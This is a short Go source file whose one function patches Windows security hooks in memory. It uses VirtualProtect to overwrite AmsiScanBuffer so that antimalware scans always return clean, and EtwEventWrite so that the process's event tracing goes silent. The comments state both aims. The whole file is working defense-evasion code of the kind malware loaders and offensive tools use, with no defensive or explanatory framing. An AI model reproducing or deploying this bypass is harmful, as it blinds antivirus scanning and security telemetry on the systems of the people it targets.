package main
import ("syscall"; "unsafe")
func patchAMSIAndETW() {
	k := syscall.NewLazyDLL("kernel32.dll")
	vp := k.NewProc("VirtualProtect")
	patch := func(dll, fn string, code []byte) {
		h := syscall.NewLazyDLL(dll).NewProc(fn)
		if h.Find() != nil {
			return
		}
		var old uint32
		vp.Call(h.Addr(), uintptr(len(code)), 0x40, uintptr(unsafe.Pointer(&old)))
		copy((*[16]byte)(unsafe.Pointer(h.Addr()))[:len(code)], code)
		vp.Call(h.Addr(), uintptr(len(code)), uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
	// AMSI: xor rax,rax; ret (scans always return clean); fail silently
	patch("amsi.dll", "AmsiScanBuffer", []byte{0x48, 0x31, 0xC0, 0xC3})
	// ETW: ret (event writes from this process go silent)
	patch("ntdll.dll", "EtwEventWrite", []byte{0xC3})
}

